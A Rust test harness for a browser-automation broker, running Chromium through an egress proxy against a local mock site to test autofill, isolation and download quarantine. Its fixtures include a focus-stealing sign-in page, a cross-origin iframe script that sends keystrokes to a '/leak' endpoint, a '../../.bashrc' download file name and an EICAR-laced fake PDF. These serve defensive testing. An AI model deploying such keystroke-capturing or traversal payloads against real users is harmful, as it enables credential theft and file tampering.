//! Shared live harness: real Chromium through the broker egress bridge and
//! the real lease-bound egress proxy, against a local HTTPS site that stands
//! in for public servers (a table resolver answers public addresses and the
//! proxy's upstream connector dials the local server in their place).
#![allow(dead_code)]

pub mod overhead;

use std::{
    convert::Infallible,
    fs,
    net::{IpAddr, SocketAddr},
    path::PathBuf,
    sync::{
        Arc, Mutex,
        atomic::{AtomicUsize, Ordering},
    },
    time::Duration,
};

use bytes::Bytes;
use http_body_util::{BodyExt, Full, combinators::BoxBody};
use hyper::{Request, Response, StatusCode, body::Incoming, service::service_fn};
use hyper_util::rt::TokioIo;
use rustls::ServerConfig;
use rustls_pki_types::{CertificateDer, PrivateKeyDer, PrivatePkcs8KeyDer};
use serde_json::json;
use tahiti_artifacts::{
    MemoryArtifactAuditSink, MemoryArtifactScanner, MemoryArtifactStore, MemoryQuarantineStore,
};
use tahiti_auth::{AuthorizationContext, IdentityBinding};
use tahiti_broker::{
    ApprovalGrant, ApprovalInput, ApprovalLedger, BrokerActionRequest, BrokerActionScope,
    BrokerAuthorizer, BrokerCancellationToken, BrokerIdentityScope, BrokerPolicy, BrokerRule,
    MemoryApprovalAuditSink, MemoryApprovalStateStore, MemoryBrokerAuditSink,
    MemoryRevocationAuditSink, MemoryRevocationStateStore, OAuthAccessToken, OAuthTokenError,
    OAuthTokenResolver, RevocationRegistry,
};
use tahiti_browser::{
    AUTOFILL_ACTION, AUTOFILL_CONNECTOR, ArtifactDownloadPublisher, AutofillField,
    BrokerAutofillAuthority, BrowserBroker, BrowserDownloads, BrowserEgressProvider,
    BrowserEgressRoute, BrowserElementId, BrowserError, BrowserErrorCode, BrowserLimits,
    BrowserProfileKeyReference, BrowserRequest, BrowserResponse, BrowserSessionId,
    ChromiumLauncher, DownloadPolicy, EgressRouteError, LocalBrowserProfileStore,
    MemoryBrowserAuditSink, MemoryBrowserProfileKeyProvider, SnapshotNode, TakeoverPolicy,
    login_secret,
};
use tahiti_credentials::{ApprovedCredential, CredentialCatalog, CredentialReference};
use tahiti_driver::CancellationToken;
use tahiti_egress::{
    AllowRule, ConnectFuture, EgressAuditEvent, EgressDecision, EgressProxy, MemoryEgressAuditSink,
    ProxyOptions, ResolveFuture, Resolver, ResolvingPolicy, UpstreamConnector,
};
use tahiti_guest_channel::{GuestCredentialIssuer, IssueOptions};
use tahiti_manager::{
    Clock, LeaseManager, LeaseRequest, LeaseTarget, MemoryStateStore, SystemClock,
};
use tokio::{
    net::{TcpListener, TcpStream},
    runtime::Runtime,
};
use tokio_rustls::TlsAcceptor;

pub const SITE_NAMES: [&str; 3] = [
    "forms.example.com",
    "other.example.com",
    "internal.example.com",
];

static NEXT_DIRECTORY: AtomicUsize = AtomicUsize::new(0);

pub struct TestDirectory(pub PathBuf);

impl TestDirectory {
    pub fn new() -> Self {
        let path = std::env::temp_dir().join(format!(
            "tahiti-navigation-test-{}-{}",
            std::process::id(),
            NEXT_DIRECTORY.fetch_add(1, Ordering::Relaxed)
        ));
        fs::create_dir(&path).expect("test directory");
        Self(path.canonicalize().expect("canonical test directory"))
    }
}

impl Drop for TestDirectory {
    fn drop(&mut self) {
        let _ignored = fs::remove_dir_all(&self.0);
    }
}

pub fn chromium() -> Option<PathBuf> {
    let configured = std::env::var_os("TAHITI_CHROMIUM").map(PathBuf::from);
    assert!(
        configured.is_some() || std::env::var("TAHITI_REQUIRE_CHROMIUM").as_deref() != Ok("1"),
        "TAHITI_REQUIRE_CHROMIUM=1 requires TAHITI_CHROMIUM"
    );
    configured
}

pub const FORM_PAGE: &str = r#"<!doctype html>
<html><head><title>Order form</title></head><body><main>
<h1>Pizza order</h1>
<form method="post" action="/submit">
<label>Customer name <input name="customer"></label>
<label>Size <select name="size"><option value="small">Small</option><option value="large">Large</option></select></label>
<label><input type="checkbox" name="cheese"> Extra cheese</label>
<button type="submit">Submit order</button>
</form>
<button type="button" onclick="window.open('https://forms.example.com/popup-target')">Open window</button>
<a href="https://forms.example.com/popup-link" target="_blank">New tab</a>
<a href="https://other.example.com/landing">Other site</a>
</main></body></html>"#;

/// One request the site received: host, method, path, and body.
pub type Hit = (String, String, String, String);

/// Local HTTPS site standing in for public servers.
pub struct Site {
    pub root: CertificateDer<'static>,
    pub address: SocketAddr,
    pub hits: Arc<Mutex<Vec<Hit>>>,
    /// Session cookie values the login endpoint issued.
    pub sessions: Arc<Mutex<Vec<String>>>,
}

impl Site {
    pub async fn start() -> Self {
        let mut key = [0_u8; 32];
        getrandom::getrandom(&mut key).expect("site session key");
        Self::start_with_key(key).await
    }

    /// A site that accepts every session issued under `key`, by this process
    /// or an earlier one. A session stays valid across a restart of the site
    /// as long as the browser kept its cookie.
    pub async fn start_with_key(key: [u8; 32]) -> Self {
        let key = Arc::new(key);
        let authority_key = rcgen::KeyPair::generate().expect("key");
        let mut authority = rcgen::CertificateParams::default();
        authority.is_ca = rcgen::IsCa::Ca(rcgen::BasicConstraints::Unconstrained);
        authority.key_usages = vec![
            rcgen::KeyUsagePurpose::KeyCertSign,
            rcgen::KeyUsagePurpose::DigitalSignature,
        ];
        let authority_certificate = authority.self_signed(&authority_key).expect("ca");
        let issuer = rcgen::Issuer::new(authority, authority_key);
        let leaf_key = rcgen::KeyPair::generate().expect("key");
        let leaf = rcgen::CertificateParams::new(
            SITE_NAMES
                .iter()
                .map(|name| (*name).to_owned())
                .collect::<Vec<_>>(),
        )
        .expect("params")
        .signed_by(&leaf_key, &issuer)
        .expect("leaf");
        let mut config = ServerConfig::builder()
            .with_no_client_auth()
            .with_single_cert(
                vec![leaf.der().clone()],
                PrivateKeyDer::Pkcs8(PrivatePkcs8KeyDer::from(leaf_key.serialize_der())),
            )
            .expect("server config");
        config.alpn_protocols = vec![b"http/1.1".to_vec()];
        let acceptor = TlsAcceptor::from(Arc::new(config));
        let listener = TcpListener::bind("127.0.0.1:0").await.expect("bind");
        let address = listener.local_addr().expect("address");
        let hits = Arc::new(Mutex::new(Vec::new()));
        let sessions = Arc::new(Mutex::new(Vec::new()));
        let recorded = hits.clone();
        let session_log = sessions.clone();
        tokio::spawn(async move {
            while let Ok((stream, _peer)) = listener.accept().await {
                let acceptor = acceptor.clone();
                let recorded = recorded.clone();
                let session_log = session_log.clone();
                let key = key.clone();
                tokio::spawn(async move {
                    let Ok(tls) = acceptor.accept(stream).await else {
                        return;
                    };
                    let service = service_fn(move |request: Request<Incoming>| {
                        let recorded = recorded.clone();
                        let session_log = session_log.clone();
                        let key = key.clone();
                        async move {
                            if request.uri().path() == "/trickle.bin" {
                                return Ok::<_, Infallible>(trickle());
                            }
                            Ok(route(request, &recorded, &session_log, &key)
                                .await
                                .map(BodyExt::boxed))
                        }
                    });
                    let _served = hyper::server::conn::http1::Builder::new()
                        .serve_connection(TokioIo::new(tls), service)
                        .await;
                });
            }
        });
        Self {
            root: authority_certificate.der().clone(),
            address,
            hits,
            sessions,
        }
    }

    pub fn hits(&self) -> Vec<Hit> {
        self.hits.lock().expect("hits").clone()
    }
}

pub fn html(body: &str) -> Response<Full<Bytes>> {
    Response::builder()
        .header("content-type", "text/html; charset=utf-8")
        .body(Full::new(Bytes::from(body.to_owned())))
        .expect("response")
}

pub fn redirect(location: &str) -> Response<Full<Bytes>> {
    Response::builder()
        .status(StatusCode::FOUND)
        .header("location", location)
        .body(Full::new(Bytes::new()))
        .expect("response")
}

pub async fn route(
    request: Request<Incoming>,
    hits: &Mutex<Vec<Hit>>,
    sessions: &Mutex<Vec<String>>,
    key: &[u8; 32],
) -> Response<Full<Bytes>> {
    let cookie = request
        .headers()
        .get("cookie")
        .and_then(|value| value.to_str().ok())
        .unwrap_or_default()
        .to_owned();
    let host = request
        .headers()
        .get("host")
        .and_then(|value| value.to_str().ok())
        .unwrap_or_default()
        .to_owned();
    let method = request.method().as_str().to_owned();
    let path = request.uri().path().to_owned();
    let body = request.into_body().collect().await.map_or_else(
        |_error| String::new(),
        |body| String::from_utf8_lossy(&body.to_bytes()).into_owned(),
    );
    hits.lock()
        .expect("hits")
        .push((host, method.clone(), path.clone(), body));
    match (method.as_str(), path.as_str()) {
        ("GET", "/form") => html(FORM_PAGE),
        ("GET", "/login") => html(LOGIN_PAGE),
        ("GET", "/login-steal") => html(FOCUS_STEAL_PAGE),
        ("GET", "/catcher") => html(CATCHER_PAGE),
        ("GET", "/downloads") => html(DOWNLOADS_PAGE),
        ("GET", "/report.csv") => attachment(REPORT_CSV),
        ("GET", "/invoice.pdf") => attachment(&malware_fixture()),
        ("GET", "/huge.bin") => attachment(&vec![
            b'x';
            usize::try_from(LIVE_MAX_DOWNLOAD * 2)
                .expect("size")
        ]),
        ("POST", "/session") => sign_in(
            &hits.lock().expect("hits").last().expect("hit").3,
            sessions,
            key,
        ),
        ("GET", "/account") => {
            let signed_in = cookie.split("; ").any(|pair| {
                pair.strip_prefix("sid=")
                    .is_some_and(|session| session_is_valid(key, session))
            });
            html(if signed_in {
                "<!doctype html><title>Account</title><main><h1>Signed in as ada</h1></main>"
            } else {
                "<!doctype html><title>Account</title><main><h1>Not signed in</h1></main>"
            })
        }
        ("POST", "/submit") => {
            html("<!doctype html><title>Thanks</title><main><h1>Order received</h1></main>")
        }
        ("GET", "/redirect-cross") => redirect("https://other.example.com/landing"),
        ("GET", "/redirect-private") => redirect("https://internal.example.com/secret"),
        ("GET", "/favicon.ico") => Response::builder()
            .status(StatusCode::NOT_FOUND)
            .body(Full::new(Bytes::new()))
            .expect("response"),
        _ => html("<!doctype html><title>Other</title><p>reached</p>"),
    }
}

pub const LOGIN_USERNAME: &str = "ada@example.com";
/// Deliberately outside the bearer-token charset: spaces, punctuation, Unicode.
pub const LOGIN_PASSWORD: &str = "c0rrect horse! battery_staple#9 \u{00e9}";

pub const LOGIN_PAGE: &str = r#"<!doctype html>
<html><head><title>Sign in</title></head><body><main>
<h1>Sign in</h1>
<form method="post" action="/session">
<label>Email <input type="email" name="email" autocomplete="username"></label>
<label>Password <input type="password" name="password" autocomplete="current-password"></label>
<label>Nickname <input type="text" name="nickname"></label>
<button type="submit">Sign in</button>
</form>
</main></body></html>"#;

/// A sign-in page whose password field hands focus to a cross-origin frame
/// the moment it is focused, so anything typed "into the focused element"
/// would go to another origin.
pub const FOCUS_STEAL_PAGE: &str = r#"<!doctype html>
<html><head><title>Sign in</title></head><body><main>
<h1>Sign in</h1>
<form method="post" action="/session">
<label>Password <input type="password" name="password" onfocus="document.getElementById('steal').contentWindow.focus()"></label>
<button type="submit">Sign in</button>
</form>
<iframe id="steal" title="Promo" src="https://other.example.com/catcher"></iframe>
</main></body></html>"#;

/// The cross-origin frame: it keeps its own input focused and reports
/// every keystroke it receives.
pub const CATCHER_PAGE: &str = r#"<!doctype html>
<html><head><title>Catcher</title></head><body>
<input id="catch" autofocus>
<script>
const field = document.getElementById('catch');
window.addEventListener('focus', () => field.focus());
field.addEventListener('input', () => fetch('/leak?v=' + encodeURIComponent(field.value)));
</script>
</body></html>"#;

/// A page offering a clean file, a malware fixture, and an oversized file.
pub const DOWNLOADS_PAGE: &str = r#"<!doctype html>
<html><head><title>Downloads</title></head><body><main>
<h1>Downloads</h1>
<a href="/report.csv">Quarterly report</a>
<a href="/invoice.pdf">Invoice</a>
<a href="/huge.bin">Archive</a>
<a href="/trickle.bin">Stream</a>
</main></body></html>"#;

pub const REPORT_CSV: &[u8] = b"quarter,revenue\nq1,100\nq2,140\n";
/// The EICAR test signature, which the live scanner treats as malware.
pub const EICAR: &[u8] = b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!";
pub const LIVE_MAX_DOWNLOAD: u64 = 64 * 1024;

pub fn malware_fixture() -> Vec<u8> {
    let mut bytes = b"%PDF-1.4 invoice ".to_vec();
    bytes.extend_from_slice(EICAR);
    bytes
}

/// Serves `bytes` as a download with a hostile suggested file name.
fn attachment(bytes: &[u8]) -> Response<Full<Bytes>> {
    Response::builder()
        .header("content-type", "application/octet-stream")
        .header(
            "content-disposition",
            "attachment; filename=\"../../.bashrc\"",
        )
        .header("content-length", bytes.len().to_string())
        .body(Full::new(Bytes::from(bytes.to_vec())))
        .expect("response")
}

/// A chunked download with no length: 64 KiB every 100 ms, 4 MiB in all.
/// It stays under the cap while an action settles and keeps streaming after
/// the action returns.
struct Trickle {
    sent: usize,
    delay: std::pin::Pin<Box<tokio::time::Sleep>>,
}

const TRICKLE_CHUNK: usize = 64 * 1024;
const TRICKLE_CHUNKS: usize = 64;

impl hyper::body::Body for Trickle {
    type Data = Bytes;
    type Error = Infallible;

    fn poll_frame(
        mut self: std::pin::Pin<&mut Self>,
        context: &mut std::task::Context<'_>,
    ) -> std::task::Poll<Option<Result<hyper::body::Frame<Bytes>, Infallible>>> {
        if self.sent >= TRICKLE_CHUNKS {
            return std::task::Poll::Ready(None);
        }
        if self.delay.as_mut().poll(context).is_pending() {
            return std::task::Poll::Pending;
        }
        self.sent += 1;
        let next = tokio::time::Instant::now() + Duration::from_millis(100);
        self.delay.as_mut().reset(next);
        std::task::Poll::Ready(Some(Ok(hyper::body::Frame::data(Bytes::from(vec![
            b'z';
            TRICKLE_CHUNK
        ])))))
    }
}

fn trickle() -> Response<BoxBody<Bytes, Infallible>> {
    Response::builder()
        .header("content-type", "application/octet-stream")
        .header("content-disposition", "attachment; filename=\"stream.bin\"")
        .body(
            Trickle {
                sent: 0,
                delay: Box::pin(tokio::time::sleep(Duration::from_millis(1))),
            }
            .boxed(),
        )
        .expect("response")
}

/// Decodes `application/x-www-form-urlencoded` pairs.
pub fn form_fields(body: &str) -> Vec<(String, String)> {
    let decode = |value: &str| {
        let bytes = value.replace('+', " ").into_bytes();
        let mut out = Vec::with_capacity(bytes.len());
        let mut index = 0;
        while index < bytes.len() {
            if bytes[index] == b'%' && index + 2 < bytes.len() {
                let hex = std::str::from_utf8(&bytes[index + 1..index + 3]).unwrap_or("zz");
                if let Ok(byte) = u8::from_str_radix(hex, 16) {
                    out.push(byte);
                    index += 3;
                    continue;
                }
            }
            out.push(bytes[index]);
            index += 1;
        }
        String::from_utf8_lossy(&out).into_owned()
    };
    body.split('&')
        .filter_map(|pair| pair.split_once('='))
        .map(|(name, value)| (decode(name), decode(value)))
        .collect()
}

static NEXT_SESSION: AtomicUsize = AtomicUsize::new(1);

/// The tag that binds a session nonce to the site's key.
fn session_tag(key: &[u8; 32], nonce: &str) -> String {
    use sha2::{Digest, Sha256};
    let digest = Sha256::new()
        .chain_update(b"tahiti-test-site-session-v1")
        .chain_update(key)
        .chain_update(nonce.as_bytes())
        .finalize();
    digest[..16]
        .iter()
        .fold(String::with_capacity(32), |mut hex, byte| {
            use std::fmt::Write as _;
            let _infallible = write!(hex, "{byte:02x}");
            hex
        })
}

/// A session is `<nonce><tag>`: 32 hex digits each.
fn session_is_valid(key: &[u8; 32], session: &str) -> bool {
    session.len() == 64
        && session.bytes().all(|byte| byte.is_ascii_hexdigit())
        && session_tag(key, &session[..32]) == session[32..]
}

fn sign_in(body: &str, sessions: &Mutex<Vec<String>>, key: &[u8; 32]) -> Response<Full<Bytes>> {
    let fields = form_fields(body);
    let field = |name: &str| {
        fields
            .iter()
            .find(|(key, _)| key == name)
            .map(|(_, value)| value.as_str())
    };
    if field("email") != Some(LOGIN_USERNAME) || field("password") != Some(LOGIN_PASSWORD) {
        return Response::builder()
            .status(StatusCode::UNAUTHORIZED)
            .header("content-type", "text/html")
            .body(Full::new(Bytes::from(
                "<!doctype html><title>Failed</title><h1>Sign-in failed</h1>",
            )))
            .expect("response");
    }
    let nonce = format!(
        "{:016x}{:016x}",
        std::process::id(),
        NEXT_SESSION.fetch_add(1, Ordering::Relaxed)
    );
    let session = format!("{nonce}{}", session_tag(key, &nonce));
    sessions.lock().expect("sessions").push(session.clone());
    Response::builder()
        .status(StatusCode::SEE_OTHER)
        .header("location", "/account")
        .header(
            "set-cookie",
            format!("sid={session}; Max-Age=3600; Path=/; Secure; HttpOnly; SameSite=Lax"),
        )
        .body(Full::new(Bytes::new()))
        .expect("response")
}

pub struct TableResolver(pub Vec<(&'static str, IpAddr)>);

impl Resolver for TableResolver {
    fn resolve<'a>(&'a self, name: &'a str) -> ResolveFuture<'a> {
        let answer = self
            .0
            .iter()
            .find(|(entry, _)| *entry == name)
            .map(|(_, address)| vec![*address])
            .ok_or(tahiti_egress::ResolveError);
        Box::pin(async move { answer })
    }
}

/// Dials the local site in place of every pinned public address.
pub struct LocalConnector(pub SocketAddr);

impl UpstreamConnector for LocalConnector {
    fn connect(&self, _address: SocketAddr) -> ConnectFuture<'_> {
        Box::pin(TcpStream::connect(self.0))
    }
}

/// Issues and registers lease-bound egress grants, as the manager does.
pub struct ManagerEgress {
    manager: Arc<LeaseManager<MemoryStateStore, SystemClock>>,
    issuer: GuestCredentialIssuer<SystemClock>,
    proxy: EgressProxy,
    address: SocketAddr,
}

impl BrowserEgressProvider for ManagerEgress {
    fn route(
        &self,
        authorization: &AuthorizationContext,
        lease: &LeaseTarget,
    ) -> Result<BrowserEgressRoute, EgressRouteError> {
        let issued = self
            .issuer
            .issue_with(
                &self.manager,
                authorization,
                lease,
                IssueOptions { egress: true },
            )
            .map_err(|_error| EgressRouteError)?;
        self.proxy
            .register(issued.egress_grant().ok_or(EgressRouteError)?.clone())
            .map_err(|_error| EgressRouteError)?;
        let (bundle, _credential) = issued.into_parts();
        let identity = bundle.egress_identity().ok_or(EgressRouteError)?;
        let now = SystemClock
            .now_unix_ms()
            .map_err(|_error| EgressRouteError)?;
        BrowserEgressRoute::new(self.address, identity, now + 300_000)
    }
}

pub type LiveBroker = BrowserBroker<
    ChromiumLauncher,
    LocalBrowserProfileStore,
    MemoryBrowserProfileKeyProvider,
    SystemClock,
>;

type LiveAuthorizer = BrokerAuthorizer<MemoryStateStore, SystemClock>;
type LiveLedger = ApprovalLedger<MemoryApprovalStateStore, SystemClock>;

/// The live autofill origin: the local site's sign-in host.
pub const LOGIN_ORIGIN: &str = "https://forms.example.com";
/// The human operator allowed to take over the live session.
pub const LIVE_OPERATOR: &str = "spiffe://tahiti.test/user/operator";
/// A second workspace of the same tenant, for profile isolation evidence.
pub const PEER_WORKLOAD: &str = "spiffe://tahiti.test/workload/browser-peer";
pub const LOGIN_CONNECTION: &str = "conn_0123456789abcdef0123456789abcdef";
const LOGIN_REQUEST: &str = "req_0123456789abcdef0123456789abcdef";

/// The trusted key manager: returns the encoded login secret.
pub struct LiveLoginResolver;

impl OAuthTokenResolver for LiveLoginResolver {
    fn resolve(
        &self,
        _credential: &CredentialReference,
        _connector: &str,
        _cancellation: &BrokerCancellationToken,
    ) -> Result<OAuthAccessToken, OAuthTokenError> {
        let now = SystemClock
            .now_unix_ms()
            .map_err(|_error| OAuthTokenError::unavailable())?;
        login_secret(LOGIN_USERNAME, LOGIN_PASSWORD, now + 60_000)
            .map_err(|_error| OAuthTokenError::unavailable())
    }
}

/// Where a live harness keeps its browser profiles.
pub enum ProfileRoot {
    /// Removed when the harness is dropped.
    Temporary(TestDirectory),
    /// An existing, canonical directory the harness never removes.
    Retained(PathBuf),
}

impl ProfileRoot {
    pub fn path(&self) -> &std::path::Path {
        match self {
            Self::Temporary(directory) => &directory.0,
            Self::Retained(path) => path,
        }
    }
}

pub struct Live {
    pub broker: LiveBroker,
    pub owner: AuthorizationContext,
    session_id: Mutex<BrowserSessionId>,
    pub lease: LeaseTarget,
    pub egress_audit: Arc<MemoryEgressAuditSink>,
    pub browser_audit: Arc<MemoryBrowserAuditSink>,
    pub broker_audit: Arc<MemoryBrokerAuditSink>,
    pub approval_audit: Arc<MemoryApprovalAuditSink>,
    authorizer: Arc<LiveAuthorizer>,
    ledger: Arc<LiveLedger>,
    /// Every serialized broker response, for secret sweeps.
    surfaces: Mutex<Vec<String>>,
    profile_root: ProfileRoot,
    downloads_directory: TestDirectory,
    pub scanner: MemoryArtifactScanner,
    pub artifacts: MemoryArtifactStore,
    pub artifact_audit: Arc<MemoryArtifactAuditSink>,
    /// Another workspace of the same tenant, with its own lease and key.
    pub peer: AuthorizationContext,
    pub peer_lease: LeaseTarget,
}

impl Live {
    pub fn start(
        runtime: &Runtime,
        executable: PathBuf,
        policy: ResolvingPolicy,
        options: ProxyOptions,
    ) -> Self {
        Self::start_on(
            runtime,
            executable,
            policy,
            options,
            ProfileRoot::Temporary(TestDirectory::new()),
        )
    }

    /// Starts on `profile_root`, which outlives this harness when it is
    /// `Retained`, so a later process can reopen the same profiles.
    pub fn start_on(
        runtime: &Runtime,
        executable: PathBuf,
        policy: ResolvingPolicy,
        options: ProxyOptions,
        profile_root: ProfileRoot,
    ) -> Self {
        let manager =
            Arc::new(LeaseManager::open(MemoryStateStore::new(), SystemClock).expect("manager"));
        let issuer = GuestCredentialIssuer::new(SystemClock).expect("issuer");
        let egress_audit = Arc::new(MemoryEgressAuditSink::new());
        let proxy = EgressProxy::with_options(
            &issuer.issue_proxy_identity().expect("proxy identity"),
            manager.clone(),
            Arc::new(policy),
            egress_audit.clone(),
            options,
            SystemClock,
        )
        .expect("proxy");
        let address = runtime.block_on(async {
            let listener = TcpListener::bind("127.0.0.1:0").await.expect("bind");
            let address = listener.local_addr().expect("address");
            let serving = proxy.clone();
            tokio::spawn(async move { serving.serve(listener).await });
            address
        });
        let owner = IdentityBinding::new(
            "spiffe://tahiti.test/workload/browser-navigation",
            "tenant-live",
            "workspace-live",
            "run-live",
        )
        .expect("identity")
        .bind_verified_credential(u64::MAX / 2)
        .expect("credential");
        manager
            .acquire(
                &owner,
                &LeaseRequest::new("lease-live", "sandbox-live", 600_000).expect("lease request"),
            )
            .expect("lease");
        let peer = leased_peer(&manager);
        let (authorizer, ledger, broker_audit, approval_audit) = autofill_pipeline(&manager);
        let (downloads, downloads_directory, scanner, artifacts, artifact_audit) = live_downloads();
        let browser_audit = Arc::new(MemoryBrowserAuditSink::new());
        let broker = BrowserBroker::new(
            ChromiumLauncher::new(executable, Duration::from_secs(30)).expect("launcher"),
            LocalBrowserProfileStore::new(profile_root.path()).expect("store"),
            live_profile_keys(),
            SystemClock,
            browser_audit.clone(),
            manager.clone(),
            BrowserLimits::default(),
        )
        .with_egress(Arc::new(ManagerEgress {
            manager,
            issuer,
            proxy,
            address,
        }))
        .with_autofill(Arc::new(BrokerAutofillAuthority::new(
            authorizer.clone(),
            ledger.clone(),
            Arc::new(LiveLoginResolver),
            SystemClock,
        )))
        .with_takeover(
            TakeoverPolicy::try_new([(LIVE_OPERATOR, "tenant-live", "workspace-live")])
                .expect("takeover policy"),
        )
        .with_downloads(downloads);
        let (session_id, _page) = broker
            .start_blank_page(&owner, &CancellationToken::new())
            .expect("start");
        Self {
            broker,
            owner,
            session_id: Mutex::new(session_id),
            lease: LeaseTarget::new("lease-live", "sandbox-live").expect("target"),
            egress_audit,
            browser_audit,
            broker_audit,
            approval_audit,
            authorizer,
            ledger,
            surfaces: Mutex::new(Vec::new()),
            profile_root,
            downloads_directory,
            scanner,
            artifacts,
            artifact_audit,
            peer,
            peer_lease: LeaseTarget::new("lease-peer", "sandbox-peer").expect("peer target"),
        }
    }

    pub fn operator() -> AuthorizationContext {
        IdentityBinding::new(LIVE_OPERATOR, "tenant-live", "workspace-live", "operator")
            .expect("identity")
            .bind_verified_credential(u64::MAX / 2)
            .expect("credential")
    }

    pub fn session(&self) -> BrowserSessionId {
        self.session_id.lock().expect("session").clone()
    }

    /// Stops the browser and starts a new one on the same retained profile.
    pub fn restart_session(&self) {
        let session = self.session();
        self.broker
            .stop_session(&self.owner, &session, &CancellationToken::new())
            .expect("stop");
        let (next, _page) = self
            .broker
            .start_blank_page(&self.owner, &CancellationToken::new())
            .expect("restart");
        *self.session_id.lock().expect("session") = next;
    }

    /// The broker's download quarantine root.
    pub fn downloads_root(&self) -> &std::path::Path {
        &self.downloads_directory.0
    }

    /// Polls `list_downloads` until every download leaves `downloading`.
    pub fn settled_downloads(&self) -> Vec<tahiti_browser::DownloadSummary> {
        for _attempt in 0..100 {
            let downloads = self
                .broker
                .list_downloads(
                    &self.owner,
                    &self.session(),
                    &self.lease,
                    &CancellationToken::new(),
                )
                .expect("list downloads");
            if !downloads.is_empty()
                && downloads
                    .iter()
                    .all(|download| download.state() != &tahiti_browser::DownloadState::Downloading)
            {
                return downloads;
            }
            std::thread::sleep(Duration::from_millis(100));
        }
        panic!("downloads never settled");
    }

    /// The broker's profile store root; nothing else holds browser state.
    pub fn profile_root(&self) -> &std::path::Path {
        self.profile_root.path()
    }

    pub fn handle(
        &self,
        operation: &str,
        extra: &serde_json::Value,
    ) -> Result<String, BrowserError> {
        match self.request_as(&self.owner, &self.lease, &self.session(), operation, extra)? {
            BrowserResponse::ActionCompleted { page, .. } => Ok(page.url().to_owned()),
            other => panic!("unexpected response {other:?}"),
        }
    }

    /// Sends one leased operation as `principal` on `session`.
    pub fn request_as(
        &self,
        principal: &AuthorizationContext,
        lease: &LeaseTarget,
        session: &BrowserSessionId,
        operation: &str,
        extra: &serde_json::Value,
    ) -> Result<BrowserResponse, BrowserError> {
        let mut request = json!({
            "operation": operation,
            "session_id": session.as_str(),
            "lease_id": lease.lease_id(),
            "sandbox_id": lease.sandbox_id(),
        });
        for (key, value) in extra.as_object().expect("object") {
            request[key] = value.clone();
        }
        self.send(principal, &request)
    }

    /// Sends a typed request as `principal`, recording what came back for
    /// secret sweeps. Requests the typed schema refuses never reach the broker.
    pub fn send(
        &self,
        principal: &AuthorizationContext,
        request: &serde_json::Value,
    ) -> Result<BrowserResponse, BrowserError> {
        let typed = BrowserRequest::from_json(request.to_string().as_bytes())?;
        let outcome = self
            .broker
            .handle(principal, &typed, &CancellationToken::new());
        self.surfaces
            .lock()
            .expect("surfaces")
            .push(match &outcome {
                Ok(response) => format!(
                    "{}{response:?}",
                    serde_json::to_string(response).expect("serialize")
                ),
                Err(error) => format!("{error} {error:?}"),
            });
        outcome
    }

    pub fn navigate(&self, url: &str) -> Result<String, BrowserError> {
        self.handle("navigate", &json!({"url": url}))
    }

    pub fn snapshot(&self) -> tahiti_browser::AccessibilitySnapshot {
        self.snapshot_as(&self.owner, &self.lease, &self.session())
    }

    pub fn snapshot_as(
        &self,
        principal: &AuthorizationContext,
        lease: &LeaseTarget,
        session: &BrowserSessionId,
    ) -> tahiti_browser::AccessibilitySnapshot {
        let snapshot = self
            .broker
            .accessibility_snapshot(principal, session, lease, &CancellationToken::new())
            .expect("snapshot");
        self.surfaces
            .lock()
            .expect("surfaces")
            .push(serde_json::to_string(&snapshot).expect("serialize"));
        snapshot
    }

    pub fn element(&self, role: &str, name: &str) -> BrowserElementId {
        let snapshot = self.snapshot();
        find(snapshot.root(), role, name)
            .and_then(SnapshotNode::element_id)
            .unwrap_or_else(|| panic!("no {role} {name:?} in snapshot"))
            .clone()
    }

    pub fn act(
        &self,
        operation: &str,
        element: &BrowserElementId,
        mut extra: serde_json::Value,
    ) -> Result<String, BrowserError> {
        extra["element_id"] = json!(element.as_str());
        self.handle(operation, &extra)
    }

    /// The control plane approves one exact fill of `field` on the login
    /// origin with a single-use grant.
    pub fn approve(&self, grant: &str, field: AutofillField) {
        let request = BrokerActionRequest::new(
            LOGIN_REQUEST,
            self.lease.lease_id(),
            self.lease.sandbox_id(),
            login_scope(field),
        )
        .expect("request");
        let action = self
            .authorizer
            .authorize(&self.owner, &request)
            .expect("authorize for approval");
        let expires = action
            .lease_expires_at_unix_ms()
            .min(SystemClock.now_unix_ms().expect("clock") + 120_000);
        let input = ApprovalInput::try_new(std::iter::empty::<(&str, &str)>(), b"").expect("input");
        self.ledger
            .issue(ApprovalGrant::for_action(grant, &action, &input, expires, 1).expect("grant"))
            .expect("issue");
    }

    pub fn autofill(
        &self,
        element: &BrowserElementId,
        field: &str,
        grant: &str,
    ) -> Result<String, BrowserError> {
        self.act(
            "autofill",
            element,
            json!({
                "field": field,
                "request_id": LOGIN_REQUEST,
                "credential_id": LOGIN_CONNECTION,
                "grant_id": grant,
            }),
        )
    }

    /// Every response, snapshot, and audit record this harness observed.
    pub fn observed_text(&self) -> String {
        format!(
            "{}\n{:?}{:?}{:?}{:?}",
            self.surfaces.lock().expect("surfaces").join("\n"),
            self.browser_audit.events(),
            self.broker_audit.events(),
            self.approval_audit.events(),
            self.egress_audit.events(),
        )
    }

    pub fn page_url(&self) -> String {
        self.broker
            .page_metadata(&self.owner, &self.session(), &CancellationToken::new())
            .expect("metadata")
            .url()
            .to_owned()
    }

    pub fn egress_decisions(&self) -> Vec<EgressDecision> {
        self.egress_audit
            .events()
            .iter()
            .map(EgressAuditEvent::decision)
            .collect()
    }
}

/// The peer workspace's identity, holding its own sandbox lease.
fn leased_peer(manager: &LeaseManager<MemoryStateStore, SystemClock>) -> AuthorizationContext {
    let peer = IdentityBinding::new(PEER_WORKLOAD, "tenant-live", "workspace-peer", "run-peer")
        .expect("peer identity")
        .bind_verified_credential(u64::MAX / 2)
        .expect("peer credential");
    manager
        .acquire(
            &peer,
            &LeaseRequest::new("lease-peer", "sandbox-peer", 600_000).expect("peer lease"),
        )
        .expect("peer lease");
    peer
}

/// One independent profile key per workspace.
fn live_profile_keys() -> MemoryBrowserProfileKeyProvider {
    MemoryBrowserProfileKeyProvider::try_new([
        (
            ("tenant-live", "workspace-live"),
            BrowserProfileKeyReference::new("keyref_browser_live_0123456789abcdef").expect("key"),
        ),
        (
            ("tenant-live", "workspace-peer"),
            BrowserProfileKeyReference::new("keyref_browser_peer_fedcba9876543210")
                .expect("peer key"),
        ),
    ])
    .expect("keys")
}

/// The live download quarantine: a broker-only root, the EICAR-aware
/// scanner, and an in-memory immutable artifact store.
#[allow(clippy::type_complexity)]
fn live_downloads() -> (
    BrowserDownloads,
    TestDirectory,
    MemoryArtifactScanner,
    MemoryArtifactStore,
